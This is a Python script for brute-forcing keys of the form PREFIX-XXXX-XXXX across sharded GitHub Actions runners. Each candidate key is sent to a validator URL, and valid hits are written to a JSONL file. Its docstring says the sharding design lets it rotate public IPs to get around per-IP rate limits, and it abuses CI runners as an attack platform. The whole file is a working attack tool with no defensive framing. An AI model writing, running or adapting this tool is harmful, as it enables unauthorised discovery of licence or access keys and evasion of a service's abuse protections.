#!/usr/bin/env python3
"""
Brute forcer for keys of the form PREFIX-XXXX-XXXX-...
Designed to run inside a GitHub Actions runner as one shard of N.

Design:
- Full keyspace is deterministic for (prefix, groups, charset).
- Each runner (shard) takes every TOTAL-th index; subshards splits its slice
  further into SUBSHARDS contiguous runs so it can rotate public IPs / hit
  per-IP limits without redoing work.
- With no --validator-url, it walks the space and counts (dry-run / sanity).
- With --validator-url, it GETs url?key=<key> and checks the JSON field.
- Every valid hit is appended immediately to the output JSONL so a killed
  job still leaves evidence behind.
"""
import argparse
import itertools
import json
import os
import sys
import time
import urllib.parse
import urllib.request
import urllib.error

def build_alphabet(charset: str):
    seen = set()
    out = []
    for c in charset:
        if c not in seen:
            seen.add(c)
            out.append(c)
    return out

def total_keyspace(charset_len: int, groups: int, group_len: int = 4) -> int:
    return charset_len ** (groups * group_len)

def key_from_index(idx: int, groups: int, alphabet, group_len: int = 4) -> str:
    """Decode idx into groups*group_len alphabet characters, base-N."""
    base = len(alphabet)
    n = groups * group_len
    chars = []
    x = idx
    for _ in range(n):
        chars.append(alphabet[x % base])
        x //= base
    chars.reverse()
    grouped = ["".join(chars[i:i+group_len]) for i in range(0, n, group_len)]
    return "-".join(grouped)

def check_key(url: str, field: str, key: str, timeout: float = 5.0):
    full = url
    if "?" in url:
        full = url + "&key=" + urllib.parse.quote(key)
    else:
        full = url + "?key=" + urllib.parse.quote(key)
    req = urllib.request.Request(full, headers={"User-Agent": "k/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            body = r.read(4096).decode("utf-8", "replace")
            try:
                data = json.loads(body)
                if isinstance(data, dict) and str(data.get(field, "")).lower() == "true":
                    return True, body[:400]
                if isinstance(data, dict) and str(data.get("ok", "")).lower() == "true":
                    return True, body[:400]
            except json.JSONDecodeError:
                if r.status == 200:
                    return True, body[:400]
    except urllib.error.HTTPError as e:
        if e.code in (401, 403):
            return False, f"http {e.code}"
        return False, f"http {e.code}"
    except (urllib.error.URLError, TimeoutError, OSError):
        return False, "net"
    return False, ""

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--prefix", required=True)
    ap.add_argument("--groups", type=int, required=True)
    ap.add_argument("--charset", required=True)
    ap.add_argument("--shard", type=int, required=True)
    ap.add_argument("--total", type=int, required=True)
    ap.add_argument("--subshards", type=int, default=1)
    ap.add_argument("--validator-url", default="")
    ap.add_argument("--validator-field", default="valid")
    ap.add_argument("--out", required=True)
    ap.add_argument("--group-len", type=int, default=4)
    ap.add_argument("--sleep", type=float, default=0.0)
    ap.add_argument("--max-seconds", type=int, default=0,
                    help="Optional self-limit; GitHub kills at 6h anyway")
    args = ap.parse_args()

    alphabet = build_alphabet(args.charset)
    group_len = args.group_len
    n = args.groups * group_len
    total = total_keyspace(len(alphabet), args.groups, group_len)
    print(f"[*] keyspace = {len(alphabet)}^{n} = {total:,}", flush=True)
    print(f"[*] shard {args.shard}/{args.total}, subshards={args.subshards}", flush=True)

    # outer stride: every TOTAL-th key belongs to this runner
    outer_step = args.total
    # inner stride: split runner's slice into SUBSHARDS contiguous blocks
    my_count = total // args.total + (1 if args.shard < total % args.total else 0)

    # assign this shard a chunk; then split that chunk into subshards
    start = args.shard
    sub_size = max(1, my_count // args.subshards)

    out = open(args.out, "a", buffering=1)
    hits = 0
    scanned = 0
    t0 = time.time()

    for sub in range(args.subshards):
        # contiguous block of the shard's own strided sequence
        block_first = start + sub * sub_size * outer_step
        block_last = block_first + sub_size * outer_step
        if block_first >= total:
            break
        idx = block_first
        while idx < min(block_last, total):
            scanned += 1
            body = key_from_index(idx, args.groups, alphabet, group_len)
            fullkey = f"{args.prefix}-{body}"
            if args.validator_url:
                ok, resp = check_key(args.validator_url, args.validator_field, fullkey)
                if ok:
                    hits += 1
                    rec = {"key": fullkey, "idx": idx, "response": resp,
                           "shard": args.shard, "ts": int(time.time())}
                    out.write(json.dumps(rec) + "\n")
                    print(f"[+] HIT {fullkey}", flush=True)
                if args.sleep:
                    time.sleep(args.sleep)
            else:
                # dry-run: only emit milestones so GH doesn't choke
                if scanned % 100_000 == 0:
                    print(f"[.] scanned={scanned:,} rate={scanned/(time.time()-t0):.0f}/s",
                          flush=True)
            idx += outer_step
        if args.max_seconds and (time.time() - t0) > args.max_seconds:
            print("[!] time limit hit, stopping cleanly", flush=True)
            break

    out.close()
    print(f"[*] done shard={args.shard} scanned={scanned:,} hits={hits}", flush=True)
    # emit a completion record so the report can see this shard's coverage
    with open(args.out, "a") as f:
        f.write(json.dumps({"_done": True, "shard": args.shard,
                            "scanned": scanned, "hits": hits}) + "\n")

if __name__ == "__main__":
    main()
